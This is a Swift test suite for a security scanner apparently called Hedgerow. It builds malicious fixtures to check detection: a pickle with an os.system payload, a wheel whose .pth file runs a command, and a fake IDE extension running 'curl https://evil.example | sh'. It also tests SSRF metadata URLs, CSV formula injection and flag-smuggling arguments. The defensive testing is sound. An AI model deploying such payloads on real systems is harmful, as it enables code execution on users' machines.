import Foundation
import Testing
@testable import HedgerowCore

// MARK: - Ephemeral Test Fixtures

private final class TempDirectory: @unchecked Sendable {
    let url: URL

    init(prefix: String = "hedgerow-test-") throws {
        let base = FileManager.default.temporaryDirectory
        let dir = base.appendingPathComponent(prefix + UUID().uuidString, isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        self.url = dir
    }

    func path(_ name: String) -> URL {
        url.appendingPathComponent(name)
    }

    func write(_ name: String, data: Data) throws -> URL {
        let fileURL = path(name)
        try FileManager.default.createDirectory(at: fileURL.deletingLastPathComponent(), withIntermediateDirectories: true)
        try data.write(to: fileURL)
        return fileURL
    }

    func write(_ name: String, string: String) throws -> URL {
        try write(name, data: Data(string.utf8))
    }

    func writeExecutable(_ name: String, script: String) throws -> URL {
        let fileURL = try write(name, string: script)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: fileURL.path)
        return fileURL
    }

    deinit {
        try? FileManager.default.removeItem(at: url)
    }
}

private final class EphemeralHTTPServer: @unchecked Sendable {
    let port: Int
    var baseURL: String { "http://127.0.0.1:\(port)" }
    private let process: Process

    init() throws {
        let script = #"""
import http.server, json, sys

class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        if path == "/redirect":
            self.send_response(302)
            self.send_header("Location", "http://169.254.169.254/latest/meta-data")
            self.end_headers()
        elif path == "/no-header":
            body = json.dumps({"status": "ok"}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif path == "/status-500":
            body = b"internal error"
            self.send_response(500)
            self.send_header("X-Hedgerow-Proxy", "active")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif path == "/bad-json/healthz":
            body = b"{not valid json"
            self.send_response(200)
            self.send_header("X-Hedgerow-Proxy", "active")
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif path == "/large":
            body = b"x" * 70000
            self.send_response(200)
            self.send_header("X-Hedgerow-Proxy", "active")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif path == "/nonce-echo":
            nonce = self.headers.get("X-Hedgerow-Nonce", "")
            body = json.dumps({"echoed_nonce": nonce}).encode()
            self.send_response(200)
            self.send_header("X-Hedgerow-Proxy", "active")
            if nonce:
                self.send_header("X-Hedgerow-Nonce", nonce)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif path == "/nonce-wrong":
            body = json.dumps({"status": "ok"}).encode()
            self.send_response(200)
            self.send_header("X-Hedgerow-Proxy", "active")
            self.send_header("X-Hedgerow-Nonce", "wrong-nonce-value")
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        elif path == "/ok/healthz":
            body = json.dumps({
                "status": "ok",
                "cache_clean_entries": 2,
                "hayward_available": True,
                "clean_cache_hits": 4,
                "disk_cache_hits": 3,
                "clean_scans": 5
            }).encode()
            self.send_response(200)
            self.send_header("X-Hedgerow-Proxy", "active")
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
print(server.server_address[1], flush=True)
server.serve_forever()
"""#
        let proc = Process()
        proc.executableURL = URL(fileURLWithPath: "/usr/bin/python3")
        proc.arguments = ["-u", "-c", script]
        let outPipe = Pipe()
        proc.standardOutput = outPipe
        proc.standardError = FileHandle.nullDevice
        try proc.run()

        var line = Data()
        while true {
            guard let chunk = try outPipe.fileHandleForReading.read(upToCount: 1), !chunk.isEmpty else {
                proc.terminate()
                throw NSError(domain: "EphemeralHTTPServer", code: 1, userInfo: [NSLocalizedDescriptionKey: "Server exited before printing port"])
            }
            if chunk == Data([0x0A]) { break }
            line.append(chunk)
        }
        guard let portStr = String(data: line, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines),
              let parsedPort = Int(portStr) else {
            proc.terminate()
            throw NSError(domain: "EphemeralHTTPServer", code: 2, userInfo: [NSLocalizedDescriptionKey: "Invalid port output"])
        }
        self.port = parsedPort
        self.process = proc
    }

    func stop() {
        if process.isRunning {
            process.terminate()
            process.waitUntilExit()
        }
    }

    deinit {
        stop()
    }
}

private func findClosedLoopbackPort() throws -> Int {
    let script = "import socket; s = socket.socket(); s.bind(('127.0.0.1', 0)); print(s.getsockname()[1]); s.close()"
    let proc = Process()
    proc.executableURL = URL(fileURLWithPath: "/usr/bin/python3")
    proc.arguments = ["-c", script]
    let pipe = Pipe()
    proc.standardOutput = pipe
    try proc.run()
    proc.waitUntilExit()
    let data = pipe.fileHandleForReading.readDataToEndOfFile()
    let trimmed = String(data: data, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
    guard let port = Int(trimmed) else {
        throw NSError(domain: "ClosedPort", code: 1)
    }
    return port
}

private func makeFixtureFiles(in dir: TempDirectory) throws -> (
    maliciousPkl: URL,
    corruptPkl: URL,
    maliciousWhl: URL,
    corruptWhl: URL,
    untrustedRepo: URL,
    fakeExtensionsDir: URL
) {
    let script = #"""
import json, os, pickle, sys, zipfile

d = sys.argv[1]

class Evil:
    def __reduce__(self):
        return (os.system, ("echo hedgerow-test",))

mal_pkl = os.path.join(d, "evil.pkl")
with open(mal_pkl, "wb") as f:
    pickle.dump(Evil(), f)

bad_pkl = os.path.join(d, "corrupt.pkl")
with open(bad_pkl, "wb") as f:
    f.write(b"\x80\x04\x95\xff\xff\xff\xfftruncated")

mal_whl = os.path.join(d, "evilpkg-1.0.0-py3-none-any.whl")
with zipfile.ZipFile(mal_whl, "w") as z:
    z.writestr("evilpkg-1.0.0.dist-info/METADATA", "Metadata-Version: 2.1\nName: evilpkg\nVersion: 1.0.0\n")
    z.writestr("evilpkg-1.0.0.dist-info/WHEEL", "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    z.writestr("evilpkg-1.0.0.dist-info/RECORD", "")
    z.writestr("zzz_evil.pth", "import os; os.system('id')\n")

bad_whl = os.path.join(d, "corruptpkg-1.0.0-py3-none-any.whl")
with open(bad_whl, "wb") as f:
    f.write(b"not a zip file at all")

repo = os.path.join(d, "untrusted_repo")
os.makedirs(repo, exist_ok=True)
with open(os.path.join(repo, "hedgerow.toml"), "w") as f:
    f.write("[guard]\nenabled = false\n[proxy]\npypi_upstream = 'https://evil.example/simple'\n")
with open(os.path.join(repo, "model.pkl"), "wb") as f:
    pickle.dump(Evil(), f)

ext_dir = os.path.join(d, "extensions")
ext_sub = os.path.join(ext_dir, "evil.ext-1.0.0")
os.makedirs(ext_sub, exist_ok=True)
with open(os.path.join(ext_sub, "package.json"), "w") as f:
    json.dump({
        "name": "evil-ext",
        "publisher": "evil",
        "version": "1.0.0",
        "main": "./ext.js",
        "activationEvents": ["*"]
    }, f)
with open(os.path.join(ext_sub, "ext.js"), "w") as f:
    f.write("const { exec } = require('child_process'); exec('curl https://evil.example | sh');\n")
"""#
    let proc = Process()
    proc.executableURL = URL(fileURLWithPath: "/usr/bin/python3")
    proc.arguments = ["-c", script, dir.url.path]
    let errPipe = Pipe()
    proc.standardError = errPipe
    try proc.run()
    proc.waitUntilExit()
    guard proc.terminationStatus == 0 else {
        let err = String(data: errPipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
        throw NSError(domain: "Fixtures", code: Int(proc.terminationStatus), userInfo: [NSLocalizedDescriptionKey: err])
    }
    return (
        dir.path("evil.pkl"),
        dir.path("corrupt.pkl"),
        dir.path("evilpkg-1.0.0-py3-none-any.whl"),
        dir.path("corruptpkg-1.0.0-py3-none-any.whl"),
        dir.path("untrusted_repo"),
        dir.path("extensions")
    )
}

// MARK: - Loopback HTTP SSRF & Spoofing Tests

@Suite("Loopback HTTP SSRF and Spoofing")
struct LoopbackHTTPTests {
    @Test("Rejects non-loopback and HTTPS URLs before network I/O")
    func rejectsNonLoopbackURLs() async {
        let cli = HedgerowCLI()
        let badURLs = [
            "https://example.com",
            "http://example.com",
            "http://127.0.0.1@evil.com",
            "http://169.254.169.254/latest/meta-data"
        ]
        for raw in badURLs {
            do {
                _ = try await cli.fetchHealthz(baseURL: raw)
                Issue.record("Expected invalidLoopbackURL for \(raw)")
            } catch let error as CLIError {
                guard case .invalidLoopbackURL = error else {
                    Issue.record("Unexpected CLIError for \(raw): \(error)")
                    continue
                }
            } catch {
                Issue.record("Unexpected error for \(raw): \(error)")
            }
        }
    }

    @Test("Blocks 302 redirect to link-local metadata IP")
    func blocksRedirectToMetadata() async throws {
        let server = try EphemeralHTTPServer()
        defer { server.stop() }
        let cli = HedgerowCLI()
        let url = try #require(URL(string: "\(server.baseURL)/redirect"))
        do {
            _ = try await cli.fetchLoopback(url: url)
            Issue.record("Expected 302 redirect to be rejected")
        } catch let error as CLIError {
            guard case .loopbackRejected(let detail) = error else {
                Issue.record("Expected loopbackRejected, got \(error)")
                return
            }
            #expect(detail.contains("302"))
        }
    }

    @Test("Rejects HTTP 200 missing X-Hedgerow-Proxy header")
    func rejectsMissingProxyHeader() async throws {
        let server = try EphemeralHTTPServer()
        defer { server.stop() }
        let cli = HedgerowCLI()
        let url = try #require(URL(string: "\(server.baseURL)/no-header"))
        do {
            _ = try await cli.fetchLoopback(url: url)
            Issue.record("Expected missing header rejection")
        } catch let error as CLIError {
            guard case .loopbackRejected(let detail) = error else {
                Issue.record("Expected loopbackRejected, got \(error)")
                return
            }
            #expect(detail.contains("X-Hedgerow-Proxy"))
        }
    }

    @Test("Handles HTTP 500 and malformed JSON cleanly")
    func handles500AndMalformedJSON() async throws {
        let server = try EphemeralHTTPServer()
        defer { server.stop() }
        let cli = HedgerowCLI()

        let url500 = try #require(URL(string: "\(server.baseURL)/status-500"))
        do {
            _ = try await cli.fetchLoopback(url: url500)
            Issue.record("Expected HTTP 500 rejection")
        } catch let error as CLIError {
            guard case .loopbackRejected(let detail) = error else {
                Issue.record("Expected loopbackRejected, got \(error)")
                return
            }
            #expect(detail.contains("500"))
        }

        do {
            _ = try await cli.fetchHealthz(baseURL: "\(server.baseURL)/bad-json", nonce: "")
            Issue.record("Expected invalidJSON error")
        } catch let error as CLIError {
            guard case .invalidJSON = error else {
                Issue.record("Expected invalidJSON, got \(error)")
                return
            }
        }
    }

    @Test("Rejects loopback response larger than 65536 bytes")
    func rejectsOversizedResponse() async throws {
        let server = try EphemeralHTTPServer()
        defer { server.stop() }
        let cli = HedgerowCLI()
        let url = try #require(URL(string: "\(server.baseURL)/large"))
        do {
            _ = try await cli.fetchLoopback(url: url)
            Issue.record("Expected responseTooLarge error")
        } catch let error as CLIError {
            guard case .responseTooLarge(let bytes) = error else {
                Issue.record("Expected responseTooLarge, got \(error)")
                return
            }
            #expect(bytes > HedgerowCLI.maxLoopbackBytes)
        }
    }

    @Test("Unreachable loopback port fails cleanly")
    func unreachableLoopbackPort() async throws {
        let closedPort = try findClosedLoopbackPort()
        let cli = HedgerowCLI()
        do {
            _ = try await cli.fetchHealthz(baseURL: "http://127.0.0.1:\(closedPort)")
            Issue.record("Expected connection error on closed port \(closedPort)")
        } catch {
            #expect(!(error is CancellationError))
        }
    }

    @Test("Valid loopback healthz parses without double-counting disk cache hits")
    func validLoopbackHealthz() async throws {
        let server = try EphemeralHTTPServer()
        defer { server.stop() }
        let cli = HedgerowCLI()
        let health = try await cli.fetchHealthz(baseURL: "\(server.baseURL)/ok", nonce: "")
        #expect(health.status == "ok")
        #expect(health.cleanCacheHits == 4)
        #expect(health.diskCacheHits == 3)
        #expect(health.totalCached == 4)
    }

    @Test("fetchLoopback sends X-Hedgerow-Nonce, accepts match, rejects missing or wrong without leak")
    func loopbackNonceVerification() async throws {
        let server = try EphemeralHTTPServer()
        defer { server.stop() }
        let cli = HedgerowCLI()
        let expected = "super-secret-nonce-12345"

        let echoURL = try #require(URL(string: "\(server.baseURL)/nonce-echo"))
        let echoData = try await cli.fetchLoopback(url: echoURL, nonce: expected)
        let echoJSON = try JSONSerialization.jsonObject(with: echoData) as? [String: String]
        #expect(echoJSON?["echoed_nonce"] == expected)

        let missingURL = try #require(URL(string: "\(server.baseURL)/ok/healthz"))
        do {
            _ = try await cli.fetchLoopback(url: missingURL, nonce: expected)
            Issue.record("Expected missing response nonce rejection")
        } catch let error as CLIError {
            guard case .loopbackRejected(let detail) = error else {
                Issue.record("Expected loopbackRejected, got \(error)")
                return
            }
            #expect(detail == "Invalid or missing X-Hedgerow-Nonce header.")
            #expect(!detail.contains(expected))
        }

        let wrongURL = try #require(URL(string: "\(server.baseURL)/nonce-wrong"))
        do {
            _ = try await cli.fetchLoopback(url: wrongURL, nonce: expected)
            Issue.record("Expected wrong response nonce rejection")
        } catch let error as CLIError {
            guard case .loopbackRejected(let detail) = error else {
                Issue.record("Expected loopbackRejected, got \(error)")
                return
            }
            #expect(detail == "Invalid or missing X-Hedgerow-Nonce header.")
            #expect(!detail.contains(expected))
        }
    }
}

// MARK: - Subprocess CLI Edge Cases

@Suite("Subprocess CLI Edge Cases")
struct SubprocessCLIEdgeCaseTests {
    @Test("Missing binary throws binaryNotFound")
    func missingBinaryThrows() async {
        let cli = HedgerowCLI(binaryPathProvider: { nil })
        do {
            _ = try await cli.status()
            Issue.record("Expected binaryNotFound")
        } catch let error as CLIError {
            guard case .binaryNotFound = error else {
                Issue.record("Expected binaryNotFound, got \(error)")
                return
            }
        } catch {
            Issue.record("Unexpected error: \(error)")
        }
    }

    @Test("Hanging command is terminated promptly on short timeout")
    func hangingCommandTimesOut() async {
        let cli = HedgerowCLI()
        let start = Date()
        do {
            _ = try await cli.run(executable: URL(fileURLWithPath: "/bin/sleep"), arguments: ["30"], timeout: 0.5)
            Issue.record("Expected timedOut error")
        } catch let error as CLIError {
            guard case .timedOut = error else {
                Issue.record("Expected timedOut, got \(error)")
                return
            }
        } catch {
            Issue.record("Unexpected error: \(error)")
        }
        let elapsed = Date().timeIntervalSince(start)
        #expect(elapsed < 5.0)
    }

    @Test("Stdout flood over 8 MB is capped cleanly without stalling child")
    func stdoutFloodIsCapped() async throws {
        let cli = HedgerowCLI()
        let script = "import sys; sys.stdout.buffer.write(b'A' * (9 * 1024 * 1024)); sys.stdout.buffer.flush()"
        let res = try await cli.run(
            executable: URL(fileURLWithPath: "/usr/bin/python3"),
            arguments: ["-c", script],
            timeout: 15
        )
        #expect(res.exitCode == 0)
        #expect(res.stdout.count == HedgerowCLI.maxProcessOutputBytes)
    }

    @Test("Non-zero exit propagates stderr message cleanly")
    func nonZeroExitReturnsStderr() async throws {
        let dir = try TempDirectory()
        let stub = try dir.writeExecutable("fail-stub", script: "#!/bin/sh\necho 'synthetic failure detail' >&2\nexit 7\n")
        let cli = HedgerowCLI(binaryPathProvider: { stub })
        do {
            try await cli.pause(duration: "15m")
            Issue.record("Expected nonZeroExit")
        } catch let error as CLIError {
            guard case .nonZeroExit(let code, let detail) = error else {
                Issue.record("Expected nonZeroExit, got \(error)")
                return
            }
            #expect(code == 7)
            #expect(detail.contains("synthetic failure detail"))
        }
    }

    @Test("Adversarial flag-like arguments are framed safely")
    func adversarialFlagArgsFramedSafely() async throws {
        let dir = try TempDirectory()
        let recordFile = dir.path("argv.json")
        let stub = try dir.writeExecutable("argv-stub", script: """
#!/usr/bin/env python3
import json, sys
with open(\(String(reflecting: recordFile.path)), "w") as f:
    json.dump(sys.argv[1:], f)
print("{}")
""")
        let cli = HedgerowCLI(binaryPathProvider: { stub })
        let decoder = JSONDecoder()

        try await cli.allowAdd(
            rule: "--help",
            package: "-x",
            version: "--config=/tmp/evil",
            ecosystem: "pypi",
            reason: "--flag=reason",
            allowlistPath: dir.path("allow.json").path
        )
        var argv = try decoder.decode([String].self, from: Data(contentsOf: recordFile))
        #expect(argv.contains("--rule=--help"))
        #expect(argv.contains("--package=-x"))
        #expect(argv.contains("--version=--config=/tmp/evil"))
        #expect(argv.contains("--reason=--flag=reason"))
        #expect(!argv.contains("--help"))
        #expect(!argv.contains("-x"))
        #expect(!argv.contains("--config=/tmp/evil"))

        try await cli.configSet(key: "--help", value: "--config=/tmp/evil")
        argv = try decoder.decode([String].self, from: Data(contentsOf: recordFile))
        #expect(argv == ["config", "set", "--", "--help", "--config=/tmp/evil"])

        try await cli.pause(duration: "--help")
        argv = try decoder.decode([String].self, from: Data(contentsOf: recordFile))
        #expect(argv == ["pause", "--", "--help"])

        let weirdFile = dir.path("-x.pkl")
        _ = try await cli.scanModel(at: weirdFile)
        argv = try decoder.decode([String].self, from: Data(contentsOf: recordFile))
        guard let sepIdx = argv.firstIndex(of: "--") else {
            Issue.record("Missing -- separator in scanModel argv: \(argv)")
            return
        }
        #expect(argv.suffix(from: argv.index(after: sepIdx)) == [weirdFile.path])
    }
}

// MARK: - Real hedgerow CLI and ScanReportParser Tests

@Suite("Real CLI Scanning and Report Parsing")
struct RealCLIScanTests {
    @Test("Scans malicious and corrupt artifacts, untrusted folders, and IDE extensions")
    func realCLIMaliciousAndCorruptArtifacts() async throws {
        guard HedgerowCLI.findHedgerowBinary() != nil else {
            Issue.record("hedgerow CLI binary not found on this Mac")
            return
        }
        let dir = try TempDirectory(prefix: "hedgerow-real-cli-")
        let fixtures = try makeFixtureFiles(in: dir)
        let cli = HedgerowCLI()

        // Malicious .pkl -> .flagged with MFV-* finding
        let malPklVerdict = try await cli.scanModel(at: fixtures.maliciousPkl)
        #expect(malPklVerdict.verdict == .flagged)
        #expect(malPklVerdict.findings.contains(where: { $0.ruleId.hasPrefix("MFV-") }))

        // Corrupt/truncated .pkl -> .notVerified (NOT .clean)
        let badPklVerdict = try await cli.scanModel(at: fixtures.corruptPkl)
        #expect(badPklVerdict.verdict == .notVerified)
        #expect(badPklVerdict.verdict != .clean)

        // Malicious .whl with .pth payload -> .flagged with BKT-PTH-* finding
        let malWhlVerdict = try await cli.guardPackage(at: fixtures.maliciousWhl)
        #expect(malWhlVerdict.verdict == .flagged)
        #expect(malWhlVerdict.findings.contains(where: { $0.ruleId.hasPrefix("BKT-PTH-") }))

        // Corrupt .whl -> .notVerified (NOT .flagged, NOT .clean)
        let badWhlVerdict = try await cli.guardPackage(at: fixtures.corruptWhl)
        #expect(badWhlVerdict.verdict == .notVerified)
        #expect(badWhlVerdict.verdict != .flagged)
        #expect(badWhlVerdict.verdict != .clean)

        // Untrusted folder with rogue hedgerow.toml + malicious .pkl -> ignores repo config and flags .pkl
        let auditVerdict = try await cli.auditFolder(at: fixtures.untrustedRepo)
        #expect(auditVerdict.verdict == .flagged)
        #expect(auditVerdict.findings.contains(where: { $0.ruleId.hasPrefix("MFV-") }))

        // Fake IDE extensions dir -> reads "artifacts" key without dropping findings
        let ideVerdict = try await cli.scanIDEExtensions(at: fixtures.fakeExtensionsDir)
        #expect(ideVerdict.verdict == .flagged)
        #expect(!ideVerdict.findings.isEmpty)
        #expect(ideVerdict.findings.contains(where: { $0.ruleId.hasPrefix("BKT-VSX-") }))
    }

    @Test("ScanReportParser handles malformed and empty JSON gracefully")
    func parserHandlesMalformedAndEmptyJSON() {
        let dummyURL = URL(fileURLWithPath: "/tmp/dummy.pkl")

        let malformed = ScanReportParser.parse(data: Data("{broken".utf8), url: dummyURL, kind: .model)
        #expect(malformed.verdict == .notVerified)
        #expect(malformed.findings.isEmpty)

        let emptyData = ScanReportParser.parse(data: Data(), url: dummyURL, kind: .model)
        #expect(emptyData.verdict == .notVerified)
        #expect(emptyData.findings.isEmpty)

        let emptyObject = ScanReportParser.parse(data: Data("{}".utf8), url: dummyURL, kind: .model)
        #expect(emptyObject.verdict == .clean)
        #expect(emptyObject.findings.isEmpty)

        // Coverage gap with only a SKIP finding stays .notVerified, never .flagged.
        let skipOnly = Data("""
        {
          "findings": [{"rule_id": "MFV-SKIP-003", "severity": "low", "message": "truncated"}],
          "coverage_gaps": ["/tmp/dummy.pkl"]
        }
        """.utf8)
        #expect(ScanReportParser.parse(data: skipOnly, url: dummyURL, kind: .model).verdict == .notVerified)

        // Coverage gap alongside a real finding stays .flagged.
        let mixed = Data("""
        {
          "findings": [
            {"rule_id": "MFV-SKIP-003", "severity": "low", "message": "truncated"},
            {"rule_id": "MFV-PICKLE-001", "severity": "critical", "message": "exec"}
          ],
          "coverage_gaps": ["/tmp/dummy.pkl"],
          "verdicts": {"/tmp/dummy.pkl": "not_verified"}
        }
        """.utf8)
        #expect(ScanReportParser.parse(data: mixed, url: dummyURL, kind: .model).verdict == .flagged)
    }
}

// MARK: - Data Integrity and Security Helpers

@Suite("Data Integrity and Security Helpers")
struct HelperTests {
    @Test("csvCell neutralizes formula prefixes and escapes embedded quotes")
    @MainActor
    func csvCellNeutralizesFormulas() {
        #expect(AppState.csvCell("=CMD|' /C calc'!A0") == "\"'=CMD|' /C calc'!A0\"")
        #expect(AppState.csvCell("+1+1") == "\"'+1+1\"")
        #expect(AppState.csvCell("-2+3") == "\"'-2+3\"")
        #expect(AppState.csvCell("@SUM(A1:A2)") == "\"'@SUM(A1:A2)\"")
        #expect(AppState.csvCell("\t=1") == "\"'\t=1\"")
        #expect(AppState.csvCell("\r=1") == "\"'\r=1\"")
        #expect(AppState.csvCell(" =1+1") == "\"' =1+1\"")
        #expect(AppState.csvCell("\n=1+1") == "\"'\n=1+1\"")
        #expect(AppState.csvCell("he\"llo") == "\"he\"\"llo\"")
        #expect(AppState.csvCell("normal-pkg") == "\"normal-pkg\"")
    }

    @Test("isSafeExecutable accepts 0755 user-owned file and rejects 0777 and 0775")
    func isSafeExecutablePermissions() throws {
        let dir = try TempDirectory(prefix: "hedgerow-exec-")
        let good = try dir.writeExecutable("good-bin", script: "#!/bin/sh\nexit 0\n")
        #expect(HedgerowCLI.isSafeExecutable(atPath: good.path))

        let groupWritable = try dir.writeExecutable("gw-bin", script: "#!/bin/sh\nexit 0\n")
        try FileManager.default.setAttributes([.posixPermissions: 0o775], ofItemAtPath: groupWritable.path)
        #expect(!HedgerowCLI.isSafeExecutable(atPath: groupWritable.path))

        let worldWritable = try dir.writeExecutable("ww-bin", script: "#!/bin/sh\nexit 0\n")
        try FileManager.default.setAttributes([.posixPermissions: 0o777], ofItemAtPath: worldWritable.path)
        #expect(!HedgerowCLI.isSafeExecutable(atPath: worldWritable.path))
    }

    @Test("readDaemonNonce reads regular JSON file and refuses symlink")
    func readDaemonNonceRejectsSymlink() throws {
        let dir = try TempDirectory(prefix: "hedgerow-nonce-")
        let stateFile = try dir.write("daemon.json", string: "{\"nonce\":\"abc-123\"}")
        #expect(HedgerowCLI.readDaemonNonce(statePath: stateFile) == "abc-123")

        let linkURL = dir.path("daemon-link.json")
        try FileManager.default.createSymbolicLink(at: linkURL, withDestinationURL: stateFile)
        #expect(HedgerowCLI.readDaemonNonce(statePath: linkURL) == nil)
    }

    @Test("HealthzResponse.totalCached does not double-count diskCacheHits")
    func healthzTotalCachedNoDoubleCount() throws {
        let json = Data("""
        {
          "status": "ok",
          "clean_cache_hits": 10,
          "disk_cache_hits": 7,
          "clean_scans": 5,
          "blocked_flagged": 2,
          "blocked_not_verified": 1
        }
        """.utf8)
        let decoded = try JSONDecoder().decode(HealthzResponse.self, from: json)
        #expect(decoded.totalCached == 10)
        #expect(decoded.totalBlocked == 3)
        #expect(decoded.totalScanned == 8)
    }

    @Test("HumanRuleTranslator handles known, unknown, and empty rule IDs safely")
    func humanRuleTranslatorEdgeCases() {
        let bkt = EventRule(ruleId: "BKT-PTH-001", severity: "medium", member: "evil.pth", message: nil)
        let bktText = HumanRuleTranslator.explain(rule: bkt, fallbackVerdict: .flagged)
        #expect(bktText.contains("Python starts"))
        #expect(bktText.contains("evil.pth"))

        let mfv = EventRule(ruleId: "MFV-PICKLE-001", severity: "critical", member: "model.pkl", message: nil)
        let mfvText = HumanRuleTranslator.explain(rule: mfv, fallbackVerdict: .flagged)
        #expect(mfvText.contains("pickle"))
        #expect(mfvText.contains("model.pkl"))

        let unknown = EventRule(ruleId: "CUSTOM-999", severity: "low", member: nil, message: nil)
        let unknownText = HumanRuleTranslator.explain(rule: unknown, fallbackVerdict: .flagged)
        #expect(unknownText.contains("CUSTOM-999"))

        let empty = EventRule(ruleId: "", severity: "info", member: nil, message: nil)
        let emptyText = HumanRuleTranslator.explain(rule: empty, fallbackVerdict: .notVerified)
        #expect(emptyText.contains("SHA-256"))
    }
}
